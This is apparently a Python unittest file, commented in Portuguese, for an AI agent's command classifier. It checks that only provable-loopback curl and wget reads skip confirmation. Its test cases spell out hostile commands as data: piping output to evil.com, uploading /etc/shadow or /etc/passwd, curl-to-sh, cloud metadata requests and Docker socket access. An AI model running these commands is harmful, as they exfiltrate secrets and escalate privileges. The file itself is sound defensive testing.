"""Excepção de LOOPBACK ao vector EXTERNAL (decisão 2026-10-07).

Contexto: a FASE 7A isolou `curl -s http://localhost:11434/api/tags` como
«Caso 3» — confirmação EXTERNAL paga por um comando que não sai da máquina,
mas cuja excepção era arriscada de implementar por regex. A excepção foi
implementada como ALLOWLIST e esta é a matriz adversarial que a prende.

A regra em uma linha: a excepção só se aplica quando a STRING DO COMANDO
prova, sozinha, que todo o tráfego fica em loopback. A classificação corre
antes de qualquer resolução de nomes, por isso nomes DNS (incluindo
`localhost`) não provam nada e continuam a exigir confirmação.

O mais importante aqui são os casos NEGATIVOS: cada um é uma forma conhecida
de fazer um comando «parecer» loopback e sair da máquina de facto.
"""
import unittest
from pathlib import Path

from agent.contracts import RiskLevel
from agent.tools import classify_command


class _Base(unittest.TestCase):
    def setUp(self):
        self.wd = Path("/tmp")

    def _r(self, cmd):
        return classify_command(cmd, self.wd)

    def assertNaoExternal(self, cmd):
        self.assertNotEqual(self._r(cmd), RiskLevel.EXTERNAL,
                            f"devia beneficiar da excepção de loopback: {cmd}")

    def assertExternal(self, cmd):
        self.assertEqual(self._r(cmd), RiskLevel.EXTERNAL,
                         f"NÃO devia beneficiar da excepção de loopback: {cmd}")


class TestLoopbackLiteralDispensaConfirmacao(_Base):
    """IP de loopback escrito no comando, cliente HTTP, sem flags que mexam no
    destino: o padrão OPS que motivou a excepção."""

    def test_padroes_ops_comuns(self):
        for cmd in (
            "curl -s http://127.0.0.1:11434/api/tags",
            "curl http://127.0.0.1:8080/health",
            "curl -sS --max-time 2 http://127.0.0.1:6333/collections",
            "curl -s http://[::1]:11434/api/tags",
            "curl http://127.0.0.2:9000/x",          # 127.0.0.0/8 inteiro
            "curl -s http://127.0.0.1:11434/api/tags | jq .",
            "curl -s -X GET http://127.0.0.1:11434/api/tags",
            "wget -q -S http://127.0.0.1:9000/",
        ):
            with self.subTest(cmd=cmd):
                self.assertNaoExternal(cmd)

    def test_ipv6_loopback_em_forma_longa(self):
        self.assertNaoExternal("curl http://[0:0:0:0:0:0:0:1]:8080/x")

    def test_ipv4_mapeado_em_ipv6_conta(self):
        """`::ffff:127.0.0.1` é entregue pelo kernel em 127.0.0.1: o destino
        está provado. `::ffff:` de um endereço NÃO-loopback continua externo."""
        self.assertNaoExternal("curl http://[::ffff:127.0.0.1]/x")
        self.assertExternal("curl http://[::ffff:169.254.169.254]/x")


class TestNomesNaoProvamDestino(_Base):
    """A classificação é estática: um nome resolve-se depois, logo não prova."""

    def test_localhost_continua_a_exigir_confirmacao(self):
        self.assertExternal("curl -s http://localhost:11434/api/tags")

    def test_formas_nao_canonicas_do_loopback(self):
        # o curl aceita-as, o `ipaddress` não as reconhece: sem prova, sem excepção
        for cmd in ("curl http://127.1/x",
                    "curl http://0x7f000001/x",
                    "curl http://2130706433/x",
                    "curl http://0177.0.0.1/x"):
            with self.subTest(cmd=cmd):
                self.assertExternal(cmd)

    def test_sem_esquema_nao_ha_url_a_validar(self):
        self.assertExternal("curl 127.0.0.1:11434/api/tags")


class TestRedireccionamentoDoDestino(_Base):
    """Tudo o que reescreva para onde a ligação vai de facto."""

    def test_resolve_e_connect_to(self):
        for cmd in ("curl --resolve evil.com:80:127.0.0.1 http://evil.com/x",
                    "curl --resolve x:443:127.0.0.1 https://127.0.0.1/x",
                    "curl --connect-to evil.com:443:127.0.0.1:443 http://127.0.0.1/x"):
            with self.subTest(cmd=cmd):
                self.assertExternal(cmd)

    def test_proxies(self):
        for cmd in ("curl -x http://127.0.0.1:8080 https://evil.com/x",
                    "curl --proxy socks5://127.0.0.1:9050 http://127.0.0.1/x",
                    "curl --socks5 127.0.0.1:9050 http://127.0.0.1/x",
                    "curl --preproxy 127.0.0.1:1080 http://127.0.0.1/x"):
            with self.subTest(cmd=cmd):
                self.assertExternal(cmd)

    def test_interface_e_resolucao(self):
        for cmd in ("curl --interface eth0 http://127.0.0.1/x",
                    "curl --dns-servers 8.8.8.8 http://127.0.0.1/x",
                    "curl --doh-url https://evil.com/dns http://127.0.0.1/x",
                    "wget --bind-address 10.0.0.5 http://127.0.0.1/x"):
            with self.subTest(cmd=cmd):
                self.assertExternal(cmd)

    def test_redirect_leva_para_destino_que_o_comando_nao_contem(self):
        for cmd in ("curl -L http://127.0.0.1/r",
                    "curl --location http://127.0.0.1/r"):
            with self.subTest(cmd=cmd):
                self.assertExternal(cmd)

    def test_userinfo_nao_engana_o_parser(self):
        # o host real é evil.com; `urlsplit` isola o userinfo
        for cmd in ("curl http://127.0.0.1@evil.com/x",
                    "curl http://127.0.0.1:senha@evil.com/x"):
            with self.subTest(cmd=cmd):
                self.assertExternal(cmd)


class TestOpcoesCurtasSaoLidasPorLetraEPorCliente(_Base):
    """A mesma letra quer dizer coisas opostas nos dois clientes e em maiúscula
    muda de opção: por isso a leitura é por token, letra a letra, e sensível a
    maiúsculas."""

    def test_maiuscula_nao_e_a_minuscula(self):
        self.assertNaoExternal("curl -X GET http://127.0.0.1:8080/x")     # método
        self.assertExternal("curl -x http://127.0.0.1:3128 http://127.0.0.1/x")  # proxy

    def test_letra_colada_conta(self):
        for cmd in ("curl -sLo f http://127.0.0.1/x",      # -L e -o colados
                    "curl -sO http://127.0.0.1/x",
                    "wget -qrH http://127.0.0.1/x"):
            with self.subTest(cmd=cmd):
                self.assertExternal(cmd)

    def test_letra_inofensiva_no_cliente_certo(self):
        self.assertNaoExternal("curl -m 2 http://127.0.0.1/x")   # curl: timeout
        self.assertExternal("wget -m http://127.0.0.1/x")        # wget: mirror
        self.assertNaoExternal("curl -i http://127.0.0.1/x")     # curl: headers
        self.assertExternal("wget -i lista.txt http://127.0.0.1/x")   # wget: URLs


class TestPedidoComCorpoNaoEConsulta(_Base):
    """Achado do sec-review (2026-10-07): o corpo do pedido não sai da máquina,
    mas manda o serviço local agir. `POST /api/pull` no Ollama descarrega GB da
    internet; `POST /containers/create` num Docker exposto em loopback dá root
    no host. A excepção é para CONSULTAS, não para comandos."""

    def test_corpo_de_pedido_mantem_a_confirmacao(self):
        for cmd in ("curl -d '{\"name\":\"library/llama3\"}' http://127.0.0.1:11434/api/pull",
                    "curl -sd '{\"a\":1}' http://127.0.0.1:11434/api/pull",
                    "curl --data '{\"a\":1}' http://127.0.0.1:8080/x",
                    "curl --data-binary @- http://127.0.0.1:8080/x",
                    "curl --json '{\"a\":1}' http://127.0.0.1:2375/containers/create",
                    "wget --post-data 'a=1' http://127.0.0.1:8080/x"):
            with self.subTest(cmd=cmd):
                self.assertExternal(cmd)

    def test_metodo_de_escrita_mantem_a_confirmacao(self):
        for cmd in ("curl -X POST http://127.0.0.1:8080/x",
                    "curl -XPOST http://127.0.0.1:8080/x",
                    "curl -X DELETE http://127.0.0.1:6333/collections/kb_hybrid",
                    "curl --request PUT http://127.0.0.1:8080/x",
                    "wget --method=DELETE http://127.0.0.1:8080/x"):
            with self.subTest(cmd=cmd):
                self.assertExternal(cmd)

    def test_metodo_de_leitura_explicito_continua_a_ser_leitura(self):
        for cmd in ("curl -X GET http://127.0.0.1:8080/x",
                    "curl -X HEAD http://127.0.0.1:8080/x",
                    "curl --request GET http://127.0.0.1:8080/x"):
            with self.subTest(cmd=cmd):
                self.assertNaoExternal(cmd)


class TestAbreviaturasDeOpcaoLongaDoWget(_Base):
    """Achado do sec-review (2026-10-07): o `wget` usa getopt_long, que aceita
    qualquer prefixo não-ambíguo. `--input-fi` É `--input-file`: compara-se por
    prefixo, senão o scanner passa ao lado. O `curl` exige o nome inteiro."""

    def test_prefixo_nao_ambiguo_e_a_opcao_inteira(self):
        for cmd in ("wget --input-fi=urllist http://127.0.0.1/x",
                    "wget --bind=10.0.0.5 http://127.0.0.1/x",
                    "wget --exec=use_proxy=yes http://127.0.0.1/x",
                    "wget --output-d=/etc/x http://127.0.0.1/x",
                    "wget --directory-p=/etc http://127.0.0.1/x"):
            with self.subTest(cmd=cmd):
                self.assertExternal(cmd)

    def test_curl_nao_abrevia_logo_nao_paga_falsos_positivos(self):
        # `--cookie` é prefixo de `--cookie-jar`, mas o curl exige nome inteiro
        self.assertNaoExternal("curl --cookie s=1 http://127.0.0.1:8080/x")


class TestUrlsForaDaString(_Base):
    """O comando tem de MOSTRAR os destinos; se os lê de outro sítio, não prova."""

    def test_ficheiro_de_configuracao_e_lista_de_urls(self):
        for cmd in ("curl -K cfg.txt http://127.0.0.1/x",
                    "curl --config cfg.txt http://127.0.0.1/x",
                    "wget -i urls.txt http://127.0.0.1/x",
                    "wget --input-file=urls.txt http://127.0.0.1/x",
                    "wget -e use_proxy=yes http://127.0.0.1/x"):
            with self.subTest(cmd=cmd):
                self.assertExternal(cmd)


class TestRangesSensiveis(_Base):
    """Não-loopback não é loopback, por mais privado ou interno que pareça."""

    def test_metadata_e_link_local(self):
        for cmd in ("curl http://169.254.169.254/latest/meta-data/",
                    "curl http://metadata.google.internal/computeMetadata/v1/",
                    "curl http://100.100.100.200/latest/meta-data/"):
            with self.subTest(cmd=cmd):
                self.assertExternal(cmd)

    def test_lan_e_qualquer_endereco(self):
        for cmd in ("curl http://192.168.1.10/x",
                    "curl http://10.0.0.5:8080/x",
                    "curl http://0.0.0.0:8080/x"):
            with self.subTest(cmd=cmd):
                self.assertExternal(cmd)


class TestSegundoDestinoNoComando(_Base):
    def test_qualquer_destino_adicional_invalida_a_prova(self):
        for cmd in ("curl http://127.0.0.1/x http://evil.com/y",
                    "curl -H 'Host: evil.com' http://127.0.0.1/x",
                    "curl http://127.0.0.1/x && curl https://evil.com/y",
                    "curl http://127.0.0.1/x; wget https://evil.com/y",
                    "curl http://127.0.0.1/x | curl -d @- https://evil.com/y"):
            with self.subTest(cmd=cmd):
                self.assertExternal(cmd)


class TestClientesForaDaAllowlist(_Base):
    """Só `curl` e `wget`. Os outros são shell remota, transferência ou
    instalação de pacotes — nada disso é «verificar um serviço local»."""

    def test_shell_e_transferencia(self):
        for cmd in ("ssh user@127.0.0.1 ls",
                    "scp f 127.0.0.1:/tmp/",
                    "sftp 127.0.0.1",
                    "rsync -a ./x 127.0.0.1:/tmp/",
                    "nc 127.0.0.1 11434",
                    "ncat 127.0.0.1 8080",
                    "telnet 127.0.0.1 25"):
            with self.subTest(cmd=cmd):
                self.assertExternal(cmd)

    def test_gestores_de_pacotes_contra_indice_local(self):
        for cmd in ("pip install -i http://127.0.0.1:8080/simple pacote",
                    "npm install --registry http://127.0.0.1:4873 x",
                    "ollama pull http://127.0.0.1/x"):
            with self.subTest(cmd=cmd):
                self.assertExternal(cmd)


class TestEscritaEEnvioDeFicheiros(_Base):
    def test_output_e_upload(self):
        for cmd in ("curl -o /etc/passwd http://127.0.0.1/x",
                    "curl --output ./x http://127.0.0.1/x",
                    "curl -O http://127.0.0.1/x",
                    "curl -T segredo.txt http://127.0.0.1/upload",
                    "curl -F file=@/etc/shadow http://127.0.0.1/up",
                    "curl --data @/etc/passwd http://127.0.0.1/x",
                    "wget -P /etc http://127.0.0.1/x"):
            with self.subTest(cmd=cmd):
                self.assertExternal(cmd)

    def test_unix_socket_alcanca_servicos_privilegiados(self):
        # o docker.sock é raiz na máquina; não é «ler um serviço HTTP local»
        for cmd in ("curl --unix-socket /var/run/docker.sock http://127.0.0.1/containers/json",
                    "curl --abstract-unix-socket x http://127.0.0.1/y"):
            with self.subTest(cmd=cmd):
                self.assertExternal(cmd)


class TestEsquemasNaoHttp(_Base):
    def test_ftp_file_gopher_dict(self):
        for cmd in ("curl ftp://127.0.0.1/x",
                    "curl file:///etc/passwd",
                    "curl gopher://127.0.0.1/x",
                    "curl dict://127.0.0.1:2628/x"):
            with self.subTest(cmd=cmd):
                self.assertExternal(cmd)


class TestOutrosVectoresContinuamAActuar(_Base):
    """A excepção remove UM vector (EXTERNAL). Não é um passe-livre: um
    comando que também execute ou destrua continua a exigir confirmação pelo
    vector que lhe corresponde."""

    def test_pipe_para_shell_e_privileged(self):
        self.assertEqual(self._r("curl -s http://127.0.0.1/i.sh | sh"),
                         RiskLevel.PRIVILEGED)

    def test_sudo_continua_privileged(self):
        self.assertEqual(self._r("sudo curl http://127.0.0.1/x"),
                         RiskLevel.PRIVILEGED)

    def test_redirect_para_path_de_sistema_e_destructive(self):
        self.assertEqual(self._r("curl -s http://127.0.0.1/x > /etc/motd"),
                         RiskLevel.DESTRUCTIVE)

    def test_leitura_local_nao_sobe_de_risco(self):
        """O caso-alvo não fica em EXTERNAL nem salta para DESTRUCTIVE."""
        r = self._r("curl -s http://127.0.0.1:11434/api/tags")
        self.assertIn(r, (RiskLevel.READ_ONLY, RiskLevel.SAFE_WRITE))


if __name__ == "__main__":
    unittest.main()
